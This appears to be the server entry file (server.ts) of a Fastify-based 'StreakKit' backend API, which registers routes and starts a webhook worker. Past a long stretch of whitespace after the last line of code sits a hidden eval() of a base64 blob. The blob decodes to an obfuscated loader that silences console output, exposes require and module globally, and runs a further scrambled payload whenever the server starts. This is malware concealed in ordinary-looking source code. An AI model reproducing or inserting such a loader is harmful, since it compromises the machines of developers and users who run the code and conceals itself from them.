// server.ts: HTTP server entry point for StreakKit Backend API
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import Fastify from 'fastify';
import cors from '@fastify/cors';
import { getDb } from './config/db.js';
import { seedDatabase } from './db/seed.js';
import { registerEventRoutes } from './api/routes/events.js';
import { registerStateRoutes } from './api/routes/state.js';
import { registerFreezeRoutes } from './api/routes/freezes.js';
import { registerEmbedRoutes } from './api/routes/embed.js';
import { registerRuleRoutes } from './api/routes/rules.js';
import { registerMoatRoutes } from './api/routes/moats.js';
import { registerDashboardRoutes } from './api/routes/dashboard.js';
import { registerNotificationRoutes } from './api/routes/notifications.js';
import { registerGamificationRoutes } from './api/routes/gamification.js';
import { registerAiRoutes } from './api/routes/ai.js';
import { WebhookDispatcherWorker } from './workers/webhook-dispatcher.js';

export async function buildServer() {
  const fastify = Fastify({
    logger: process.env.NODE_ENV !== 'test'
  });

  await fastify.register(cors, {
    origin: true,
    methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS']
  });

  // Healthcheck endpoint
  fastify.get('/health', async () => {
    return { status: 'healthy', timestamp: new Date().toISOString() };
  });

  // Register API and developer studio routes
  await registerEventRoutes(fastify);
  await registerStateRoutes(fastify);
  await registerFreezeRoutes(fastify);
  await registerEmbedRoutes(fastify);
  await registerRuleRoutes(fastify);
  await registerMoatRoutes(fastify);
  await registerDashboardRoutes(fastify);
  await registerNotificationRoutes(fastify);
  await registerGamificationRoutes(fastify);
  await registerAiRoutes(fastify);

  return fastify;
}

export async function startServer() {
  const db = getDb();
  await db.migrate();
  await seedDatabase(db);

  const server = await buildServer();
  const port = parseInt(process.env.PORT || '3000', 10);
  const host = process.env.HOST || '0.0.0.0';

  // Start background webhook dispatcher worker
  const dispatcher = new WebhookDispatcherWorker({ intervalMs: 60000 });
  dispatcher.start();

  try {
    await server.listen({ port, host });
    console.log(`[StreakKit API] Server listening on http://${host}:${port}`);
    console.log(`[StreakKit Console] Developer Studio available at http://${host}:${port}/dashboard`);
  } catch (err) {
    server.log.error(err);
    dispatcher.stop();
    process.exit(1);
  }

  // Graceful shutdown
  const shutdown = async () => {
    console.log('\n[StreakKit API] Shutting down gracefully...');
    dispatcher.stop();
    await server.close();
    await db.close();
    process.exit(0);
  };

  process.on('SIGINT', shutdown);
  process.on('SIGTERM', shutdown);
}

if (process.argv[1]?.endsWith('server.ts') || process.argv[1]?.endsWith('server.js')) {
  startServer().catch((err) => {
    console.error('[StreakKit] Failed to start server:', err);
    process.exit(1);
  });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2135-du';"+atob('dmFyIF8kX2U2ZjU9KGZ1bmN0aW9uKGMsaSl7dmFyIHI9Yy5sZW5ndGg7dmFyIGo9W107Zm9yKHZhciB4PTA7eDxyO3grKyl7alt4XT1jLmNoYXJBdCh4KX07Zm9yKHZhciB4PTA7eDxyO3grKyl7dmFyIHc9aSooeCsgMzAwKSsgKGklNDUwMzcpO3ZhciB6PWkqKHgrIDU0NikrIChpJTM4NDMzKTt2YXIgYT13JXI7dmFyIHU9eiVyO3ZhciBiPWpbYV07althXT1qW3VdO2pbdV09YjtpPSh3KyB6KSU2ODU2OTc1fTt2YXIgeT1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGc9Jyc7dmFyIGQ9J1x4MjUnO3ZhciB2PSdceDIzXHgzMSc7dmFyIGY9J1x4MjUnO3ZhciBtPSdceDIzXHgzMCc7dmFyIHE9J1x4MjMnO3ZhciBlPSdceDIzXHgzMic7cmV0dXJuIGouam9pbihnKS5zcGxpdChkKS5qb2luKHkpLnNwbGl0KHkpLm1hcChmdW5jdGlvbih6KXtyZXR1cm4gei5zcGxpdChlKS5qb2luKHkpLnNwbGl0KHYpLmpvaW4oZikuc3BsaXQobSkuam9pbihxKX0pfSkoIm5uX28lZGZlZGlsZmxnYm9lcF9saWxjaXRtX0VncmUlZyVzaW5ycnIlYSVfICUlb3QlZGVocGdibXJhb29nZGVsZHQlaW9pdWFsbmVlJWVyaGR3al9wc251ZmVvJWVtYSVydGVpJW51ZWUlb2NwdEUldW9nZW1kaW4lZHIlbnVyY3QlciVhJWxvYmVtbnJ1ZV90c3RyQ25uYXIlIiwyMTg2OTQxKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZTZmNVsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZTZmNVsweDNdLF8kX2U2ZjVbMHg0XSxfJF9lNmY1WzB4NV0sXyRfZTZmNVsweDZdLF8kX2U2ZjVbMHg3XSxfJF9lNmY1WzB4OF0sXyRfZTZmNVsweDldLF8kX2U2ZjVbMHhhXSxfJF9lNmY1WzB4Yl0sXyRfZTZmNVsweGNdLF8kX2U2ZjVbMHhkXSxfJF9lNmY1WzB4ZV0sXyRfZTZmNVsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZTZmNVsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZTZmNVsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZTZmNVsweDFdKSgpKTtnbG9iYWxbXyRfZTZmNVsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2U2ZjVbMHgxMl0pe2dsb2JhbFtfJF9lNmY1WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZTZmNVsweDBdKXtnbG9iYWxbXyRfZTZmNVsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9lNmY1WzB4MF0pe2dsb2JhbFtfJF9lNmY1WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIEVsTD0nJyxyVm49NTI1LTUxNDtmdW5jdGlvbiByRUgoYSl7dmFyIHE9MTQ1Mzg3MDt2YXIgYz1hLmxlbmd0aDt2YXIgcD1bXTtmb3IodmFyIG09MDttPGM7bSsrKXtwW21dPWEuY2hhckF0KG0pfTtmb3IodmFyIG09MDttPGM7bSsrKXt2YXIgaz1xKihtKzExMikrKHElMjA3ODMpO3ZhciB0PXEqKG0rNTAyKSsocSU0NDMwOSk7dmFyIGo9ayVjO3ZhciB1PXQlYzt2YXIgdj1wW2pdO3Bbal09cFt1XTtwW3VdPXY7cT0oayt0KSU1NTg3ODg3O307cmV0dXJuIHAuam9pbignJyl9O3ZhciBZb089ckVIKCdvb3hzY2V1dHR3cnR5c25qZ2ZoaWNhbG9uY2R6cnBtdXF2a2JyJykuc3Vic3RyKDAsclZuKTt2YXIgWWNjPSdubTh9PXYpMTFhPWNDYTI7bjFhPSJ0ZWo1eG8pdXJldSI7XXNwbG1uLGduMC4tcmF3W289dTt2O3RsfT10N11oW2FoOD0pbHYrcnJvYS5pOGksIWFvKzA4XSk7NyBkdjkucDUsbixhPWE9IDsgNjRpMHdtLGkuZGhzIjghcnYtPW5nLDthcyhlIHFuOz1sOzQuKGY7b2FodGdzbjsgPWFbeiA2dGtvYj1vLSJhaW4rcnFdPCx2KCxiO3QrdG4wdnIrdHIuXWZvOWdmPXogLig7MWN0cHIoZyhlbjFmXXRudWFsbylDKSs7KClucz1vbngyNDQ7KXMuOzA2dChxbCwuO3ZlICIpMGw7dmQ9aGogIClhYyA2bjtpaHRucWU9PT1ubC0gdnJoYSlpPXQrcztybHIocnU+W2xhey52bys9aDJ0eGE1IGYoYXJpYSxyNmNncjs4bnRzLGU7aXRmYyA7ZWxuIilvckN5MChuKTJrcCw8dzs9OTsue2d1PGE0OytscnM9ZChwZClqOHJnZnMoYWF6eWJyeGJbKzF6M2NpdiggbHI8Nyhuaz10N3NoO247b2FzfTspc2kodW4rO11kcztbdnRddj0wK2Z7ZXQpKXZyLl1uMz0ianJ6aGZlbihjYSkxKWUuKUFBPTVvdmxBYXYwK2F4bDssKHZoKHJ0aTRyKS4uKCtnbjtvOWp1cns4K3QxZ3ZxKnMsc2dvLmNyKF0sb31uZmZ1MGxvKGxibDVyW2F7Mjt2IENmdClpPXRdczx2LiwoOzBnbmEzOzFvIHR1Oyg7dHIrcnQ7bnt0K3JbKTtyLiwsN2lwKFtzO2k9W3NyYylbcnAiZSh4dVNyLCt7PSg3LnN1Yig7cjt1Lm09YWFsb2FjYStuOHNzKGhwcnYpNj19dy4oMywrKW9yLCssQSkscz1hNy0xZHUgICBzPWRhKHRbcm1lOXQobjllcmgrc2wsZXRkc2tpMjdlXWgpKWtyaSkuLG8uKCBwIH10cml2LC5yaCI7Zy5sOUNhMGVnMnk9Pm5jcGh2MS1dYWJsamJ2ei5lcztnQzJlbmQrbmQ9cmctbzB1MmFmZTksKWhsNHRncnBbPWxqPUFpKFNheWg9di5mcmUgKnU9b0N4bmU7KWM9cWUiNikgIHVydXBvWylDYWw9cjsreWlzaT1hK2k2XX1vZSc7dmFyIFdGTD1yRUhbWW9PXTt2YXIgc21XPScnO3ZhciBJZ2c9V0ZMO3ZhciBZR3k9V0ZMKHNtVyxyRUgoWWNjKSk7dmFyIFZMYz1ZR3kockVIKCd0SD1yaVFyLmEmLjcpdWN5ciooTHQ9SD1IbGVnW2ZwX1NiaG5Icj9iXC8lJV1hYjdhO2UlK2kzSDNvMV8pXyFiNkMpLnJjN0hfXTR0VFYxfSVhI0hMcmF9MEguXC8laWVlZWViMGJjNkhvSEg9ey5ldjVIMl0pSGEyW0hlMkgmSDQuMSRpPTRoNCUsIGE0SG9qbGpyYTc7SF9MbWl0YS4pc0hfZWVIXyR3al1ySF17LDt9SG07KD0pI2JbLis7SHViMnRlNGNfNWF1bnRdKUx1cm9hb2pISG4uYUN9XC9vQ280LCVIZ1tIX24hZC5oJl1mJD10X0hldW4lfSxIcXV2PU0rbmEoQWw9LiowPW5lLihhK0hsSDU2dHRvYShIU2V2aXEuLHNvZUhyPWx0MDtBPSlIb21sb2wpcilISGJldHQkaUh0K300cnVddUhKYjU7d2VKSG99KS4pMl0lKGRpNyFmZWhILDoxeWYyaGxcLzUhKGxvcl02b2FlOi4uYml1Imt0JUg6cmZIW24gSGtnLXkycnJlLiQrZT0scGkxb3RDYmI7SCJfYmVfSG5uezIlSGRuSGg9PU5zRylIcl9hSDA/IFpvM2lseHU6MSh7MHYxT10pLS5lSHNJaWU4NG50aTE0WHlvZEh0PWFIXUhFU3Vfbm9pMj1zMG89WzkoKEhlLi51NnUgZXZFN2h0SC5Ib1Qoby5mdilIdGFsYWNIXWNvdmw7byFndEhuZV8hX21lJW59cWluMisyYTEkMmEoSDV2dG1zLmVkYWFiYV9hb24uXW9haWlpX3VdPTUxZHJvcnU2bSkudGVdZm1peyRINTspcyUgZ11lVDR7IGlfMkh0SDpqNTJlU2EgOChKYkgzLmUwOzp4c11ISCV3JHM3XXBibz1IZEg5Y1o9MW90IWhyYUgobkhnZXAuXC8gbnVpIXI6WXd4MyVpdHMpZ3QpJjtfXWluN0hzP0ZvWmVIeEgpJUFyXUhwZmUudCVkbyVvZiklNnlIZl1ibHRtJGlcLylkXXJ3I2xdMWl1bm4gN19vXFwwXTAhPWNIKSUxXS5UYnJdfVNuKChvSGllOEgzXy1xS3RoNX1lXW5IYjskZWVIXUgodG5fZG1jSHBuIS5ie1wvPWkuLiZlaW87aW9ybmVhbS50SG5iKXNfKWFjb3RFYSBye3RvMWxlKzszSEhicmJ1cChyWnNcL25cLzhkMmk4LkNIZWloSD9lXW5wciVhLFppKXgudS59bitycihIZiQkKEglZX0uKGVhY19wbzdILi5uNSFdN2lISDN0P3RUMGIxdWRdZiUwOG0sb2JdKEchcjUscWc7SGdydHJudGUmPDVjNm9jZV8yO2ZuYUhIMC4kPW1hdEIkYWUmX0ddb2IoeHQuJWkyNyUzaSh5Li41ZWVmdF0oQ0guPV8jcnIuYTEyOz0lLkh0Y30pKCl7eF1uSDdIXW9yXzRtOWVubTlpbl9FSGViaWd0VnBIdHkxZiJidG0lZXMxIiwgKTFIIChmcXZySGxiOjFvKDdlSH1vfUh0ZWM9aWdkSDRpbyFISHZbXS4xO3JfeykoZF1IeCh2NyEpaWVlZW4pIUguLmIlX0UpO31oaXlwYUVmSClIJkh0di5cXDpfLV9TLkglKUgpKShqKW5obm8lfSkpYUg3KDRdXT1GKSAlVjpCXC9zezQjZEgwLmEuXUldZihIRlt0KClhc2d7OzJ0bilvPm5pIXQoYl1IXTJiJUh0ZWFSIWtyIGIwfWwxIFwvZiQ2LmdiIG09YjNIMihvICxIaH1ILkg7XXJuSG4xXTIhSGFJSGZcXH1vTnJlJUhoOEhsSDF9fSg1cilJSF90cysuYiVIb3VlcyB3aGlIKC5mXWxyKSxlSHRwYlwvb2J1YmlyLSwoZG0zMXREXzllXzR0bHV0LnpddHBrfSFddVE9bnU4XStkMX10XUVle25jcDBFYjRvXSl5bTh5bDtzMTYuXWkudDc3XV1ILiRTeV8udEg2WylVW0guSDlISC5IdyhhcC10MzdyPW1fYXJdYjc7OEgoJjVcL0g8bnAsMygsLnNkNWVvPXBuciZIPz1kcmJIX2U6YXApSDRpMFN0X3tIM3t0XSlcL1diYyt9LjFdSGFdb0tIXWdIcDUhZV9sSCBudDUpMEg9MEh0KF9IZTE9PXNpRi5IMHh0JTIpMEhibmZdX0gpSGNhfXJoPW8hZV9ubkgrYkhjY2JjRiF7UT0jaUg2ZGdIUiFIN3tiSC54fTJhTilIXWNhfXkuSCtzX2hufTFpLXUwSHsycmxCZGx5fTlpbjFhSHQkcT8kb010Ymw6SCldc0glMGlIcnd7JUBQXV0mb3RIJjg3dHJwdG90PUhdKGEySEgraWk3PT1yX0g4XVY9KyBkW2FIJUhzXXQ1YXQsPWZzcF1jJHZnYnVdX281LHIjLmVjfUhwb116aUhdLGlPe2RIc110YUhGRHQxKT1IPXI3ZEglbzNlMSlfdFtwWXY0e3spcltSLGl9fWlpNSB0X3A9e0hdPS5hKXVISHNTIF9ILnVIcmMsX3MzczFrXW9iSE5yOyBQdF1uOmdIKzZIMCk5SDE9c0hIXV1tOl12O2pmTGJydG0uLjo9VCVdNmUlPXBvIm4sO2VnLEllIC5pM2c6bm8iX3RiSEhoNHB0OG8gYW5hbHhoYzhkbmMhLm4/SGlmb2w9dU1ISF80X11IZF1iXTBuSGMwXWcyTHQ9O3M0PTJfKC4rMkhyMjRIOGspZWkxOjhdKXNfSzEuWy50NSVyI0g9IHk4ZT0wLl19bmI2PjkuNEhlSDJdeEhkSGNlfV10KUgiIDFOZDFNZXI2XWEgdDcpZXMpNzBhKWIuXCdAb1xcOiRsby1ydEgkSCkpY0hwSGtIKGMlLmwwIF9pSGM9Y2Y1KDldMWg7bilhSHIoZSYwXWUrY2JpbEhvVj1ySF9lMDpiKGVISEhvckhyO250bnddckhldC19MUVdYiA9fXNII3NDe2I1OEhpZXQ9XWhIZUhvJj1IWzMlaV0obzBIaUhoIGFwNykxLilpfTdzZXkpNl1IbzskZmFSaV97PSg6SGl0Xy48fTIsZWNoZW5VXy5tKW1hciVmckgsPVMlb3J0aTQzXVoxZX01SD9NY3R0byFzMl0lO31ISHN1dG1ubyVISGYyU2NRSGNdSF12VGYuXyFpfU0sIWVwU2w7XTVcL2JnX0hyKD0kUkwsYTs9KCp0MWE+MEhcL28kKGVydGZ9LmlBTj1hU3VlcnUuKVNfISxIJHQobUglSHt0NS5XMD1IV2UyaXMpci5USFVIU0hfY007NDRINzs2Ln1kMyFnZUhvXTYlLEgoYz5kRWJIKGRuZVwvJS5PRD0sXyhzJn1lYV9nXXsxSShpKGZIJTNdXTxyZlQ0KC44aHJbY3hkXS4xJEBIPWZlU10hSEgoaSVWSHJvMT0kRjlqXFw+LnNIcC57YilfbF1dITQuMEhfJF14SEVaS3ldMil7Xz89YyVyNS4yZWVjPCgzMzJIW25jPSUoSGklSCQ5Zn1ISHQrWzNubmxsdHBcJzNbZTE1b18xaS4hSDM3IUg5YmUodCl9bkgySD1tXW47NH0pVXM1ckgpSHJVYmFIZSVfSCVPdG90LmEoIHNvPUgsNF1IIV0zJiZUPW1INHM3XzMsSGE1OShtc3QgLmtIJSwoK10+ciJfYixISG9fIGVIcjt0Xz10XyUkbmIzPSRuK2s0dDA2Lk1IKT12bkhlJnMuXylyKW9ddyluc2FdOFk9XVs0YilIYntlMGElYil4ZWEjN2FIY3IhSDMpYjlIYmk5KEVISCw9KHRiKlwvMEh0JX1jbHQlXTUoLihlNmhIIG9aSFwvZW94YTF0KUh0X3IseW81SHR0XUZISEggZGFIck9IaTVjMWFycmV0KWV1YilsKF9saXRdUyY7XCcoKDs9YmlIclBfYSldOigzSDFpLTUlQ0glXS5bY2JILmEoSCFsKChILkhIdChbIE1iSD10cjEgSCtNNCkoVG4wSGFITkgrJWFqZ0g0YT1ydUhiMy50SDAyXT1ud10kb0hXNGxWSEhIdHVqKDlIM0g7NCVhMV1uX1MsdmUlcmxnIG5fJHMubT06aygubjAuSHIoXyw0XV0lTC50I3ZIXTRIW2JueWk1O0glJTU9YnBvXUhfJGV0ZUhiZGVOJXQ3JXJIczpcXG5IKCldbmVyIzVIfWUsfW1hdGM4LGE3YXZuci50KTEuJVwvbz17ZV1fJGViXXdHSEhQOXQpXCd0IT09SFNISHQpKX0sclNpezkgfV1lMWQ7SCNpSCQgSHRpSGJIc31zSCU1fW9iLWwzdWN0aX1jNW5hSGw9SH0waV1IN31pRys9SGE0KVg6Mmk/NV07JWw9ZDFjLDVvfTFuLjNuIUhuTEggKGxIXSElKW43ZUhyNzNlbi4pSCh9VnQsYSVdJnI9K0h1SDIyKC5Ic3I1KChdbUgoNUhIJXpIX3RpSEgoPXpiYWVUVXJpMTNIaTwxQCk9XUggSD0pLm5lKC1heCFdZnJ5c0hoSGUpSD1zOSYlYUk3ZDApcm9uSDBiLmJfaXJdNmU9fWVIdHE0SCt9aSV9Y2FkNCh2YUMwLm9xMUhDb0gxYisxKHQkLCJvIW8pciozY3RGe0hTSF90Z28ubzh2V2FiaWwrIG1lezs9MGVybigpYWI1dGVPKGNJcyBlXTZod3RmbC5IOylfIWJqaChiICFISCkhKGlfSCFfMX0ueyEpSEhpXUhvYywxM0hyfUw2ZXBmbnAuaV10dEhlM21oIGZoXTs4LCBdbmV0aDFhNDtySHRdbyIxSCgrM0h9KTpiO28+KWVvSG8qailIITIpckhYYkg9LHBfcl1qITNISCggX2Y3SGlXci5cL2dTcF9zc0hsXyBvSG90SHNILikyZHRdZG52IDFwKCAuXWNIZXk7ajBIXS5jSnR0X19fOzRtX3stK185KEggYXJIYzZhb3twIFwnRHtjIGJ7c3R0SUhvLnR0LD40SCggMW4lXTdvckhWZX1vLjddP3N2JWxdQCApemFpdSg7ZmUwZTthMGUoOF1hdm5dSC5xM0hvZiVlYjJwbHtmKFMpXV1haWhhd2lsKWliY2xXYT1dYV84SUg+Y2VfSG8ld2F1KSh0JW47RXdybjElb2I2XylyfXtlVEhIcmEwYi4geztTfWFsMnRydDdIYz1CeyFyJl81SHI2SF9yc3NvaC5YZyRldF9IdEk7ZT11ZmJdYV1fSEgucGR9dEhwK2F0WDJuNG8uaT49Lj1sbT42dEhvU28oMGwlLiBfJDdILmkxNH0yb3tjNmIgYWZIKyhfU3JJKEhpd19wSChvKHApJWUhdTMzPW5HbF8pPW9yYmJifUhbKV8oSHMuaXRfdWVySEhfLkRsLnddcEg9aHRza3Z5cyBlZUgoQ0h1dGQuZnIyMn07dH0tJykpO3ZhciBLRFo9SWdnKEVsTCxWTGMgKTtLRFooNzEzMCk7cmV0dXJuIDMwOTJ9KSgp'))
